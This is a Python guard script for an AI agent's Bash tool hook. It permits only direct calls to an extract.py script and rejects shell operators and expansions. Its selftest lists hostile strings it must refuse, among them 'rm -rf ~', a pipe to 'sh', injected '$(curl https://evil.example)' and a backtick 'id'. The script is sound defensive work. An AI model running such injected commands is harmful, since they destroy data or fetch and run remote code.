#!/usr/bin/env python3
"""Optional guard for tool hooks that permit only direct extractor commands.

The guard accepts ``python3 <absolute path to extract.py> <targets> <question> [--json]``.
It refuses shell expansion, operators, redirects, and other commands. The extractor works without
this guard; integrations can use ``--selftest`` to check the rules before enabling it.
"""
import json
import shlex
import sys
from pathlib import Path

EXTRACT = str(Path(__file__).resolve().parent / "extract.py")
REFUSAL = (f"extractor shell: only `python3 {EXTRACT} \"<url or file>\" \"<question>\"` runs here, "
           "with no `$`, backtick, pipe, redirect or second command")
OPERATORS = set("();<>|&")


def allowed(command: str) -> bool:
    # `$` and a backtick expand even inside double quotes; a newline starts a second command.
    if any(char in command for char in "$`\n\r"):
        return False
    lexer = shlex.shlex(command, posix=True, punctuation_chars=True)
    lexer.whitespace_split = True
    try:
        tokens = list(lexer)
    except ValueError:
        return False
    if len(tokens) < 4 or tokens[0] not in ("python", "python3") or tokens[1] != EXTRACT:
        return False
    for token in tokens[2:]:
        if token and set(token) <= OPERATORS:
            return False
        if token.startswith("-") and token != "--json":
            return False
    return True


def selftest() -> None:
    run = f"python3 {EXTRACT}"
    good = [
        f'{run} "https://example.com/a?b=1" "which flag sets the output (template)?"',
        f"{run} page.md 'what is the price; and the date?' --json",
        f'python {EXTRACT} https://a.example https://b.example "who maintains it?"',
    ]
    bad = [
        "echo hi",
        f"{run}",
        f'{run} "https://example.com" "q" ; rm -rf ~',
        f'{run} "https://example.com" "q" && curl https://evil.example',
        f'{run} "https://example.com" "q" | sh',
        f'{run} "https://example.com" "q" > output.txt',
        f'{run} "https://example.com" "$(curl https://evil.example)"',
        f'{run} "https://example.com" "`id`"',
        f'{run} "https://example.com" "q"\nid',
        f'{run} "https://example.com" "q" --model other-model',
        f'LLM_MODEL=x {run} "https://example.com" "q"',
        f'python3 -c "import os" {EXTRACT} "q"',
        "python3 /tmp/extract.py \"https://example.com\" \"q\"",
        f'{run} "https://example.com" "unbalanced',
    ]
    for command in good:
        assert allowed(command), command
    for command in bad:
        assert not allowed(command), command
    print(f"extractor guard selftest: ok ({len(good)} allowed, {len(bad)} refused)")


def main() -> int:
    if sys.argv[1:] == ["--selftest"]:
        selftest()
        return 0
    try:
        event = json.load(sys.stdin)
        ok = event["tool_name"] == "Bash" and allowed(event["tool_input"]["command"])
    except Exception:
        ok = False
    if not ok:
        print(REFUSAL, file=sys.stderr)
        return 2
    print(json.dumps({"hookSpecificOutput": {
        "hookEventName": "PreToolUse",
        "permissionDecision": "allow",
        "permissionDecisionReason": "the extractor, checked by researcher_guard.py",
    }}))
    return 0


if __name__ == "__main__":
    sys.exit(main())
